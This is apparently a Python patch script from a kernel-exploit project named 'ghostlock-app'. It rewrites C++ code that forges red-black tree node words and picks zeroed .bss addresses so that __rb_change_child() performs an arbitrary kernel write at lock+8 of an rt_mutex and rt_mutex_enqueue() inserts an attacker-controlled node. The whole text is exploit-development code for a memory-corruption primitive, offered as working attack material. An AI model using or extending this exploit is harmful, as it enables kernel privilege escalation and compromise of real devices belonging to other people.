p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()

# 1) the write address must be lock+8 (root->rb_node), so derive it from the lock window
old = """            const uint64_t clean_parent = clean_alias(0x03d2e908ULL) | 1ULL;
            const uint64_t clean_target = clean_alias(0x036fd318ULL);
            const uint64_t clean_lock = clean_alias(0x03d2e808ULL);"""
new = """            /* The arbitrary write is __rb_change_child()'s root store, and the
             * root lives at lock + 8 (offsets of struct rb_root_cached inside
             * struct rt_mutex: rb_root @0x08, rb_leftmost @0x10, owner @0x18).
             * So T must be lock + 8; both live in an all-zero .bss window so the
             * chain's trylock, its top-waiter probe and its final
             * !rt_mutex_owner() early return all see zeros. */
            const uint64_t clean_lock = clean_alias(0x03d2e808ULL);
            const uint64_t clean_target = clean_lock + 8ULL;
            /* R: a second all-zero window.  The erase stores pc (1) into R,
             * which paints it black, and the following rt_mutex_enqueue() then
             * walks into R, finds zero children and inserts our node there. */
            const uint64_t clean_value = clean_alias(0x03d2e908ULL);"""
assert old in s, "clean block not found"
s = s.replace(old, new, 1)

# 2) tree words: pc = 1 (parent NULL, black), rb_right = R, rb_left = 0
old2 = """                {2, clean ? clean_parent : write_pc, "tree_pc"},
                {3, clean ? 0ULL : write_value, "tree_right"},
                {4, clean ? clean_target : 0ULL, "tree_left"},"""
new2 = """                {2, clean ? 1ULL : write_pc, "tree_pc"},
                {3, clean ? clean_value : write_value, "tree_right"},
                {4, clean ? 0ULL : 0ULL, "tree_left"},"""
assert old2 in s, "tree words not found"
s = s.replace(old2, new2, 1)

# 3) zero the pi_tree node in clean mode (it must never be used by dequeue_pi)
old3 = """                {5, std::getenv("GLK_PITREE_NULL") != nullptr ? 0ULL : write_pc, "pi_pc"},
                {6, std::getenv("GLK_PITREE_NULL") != nullptr ? 0ULL : write_value, "pi_right"},
                {7, 0, "pi_left"},"""
new3 = """                {5, (clean || std::getenv("GLK_PITREE_NULL") != nullptr) ? 0ULL : write_pc,
                 "pi_pc"},
                {6, (clean || std::getenv("GLK_PITREE_NULL") != nullptr) ? 0ULL : write_value,
                 "pi_right"},
                {7, 0, "pi_left"},"""
assert old3 in s, "pi words not found"
s = s.replace(old3, new3, 1)

open(p, 'w', encoding='utf-8', newline='').write(s)
print("clean shape fixed")
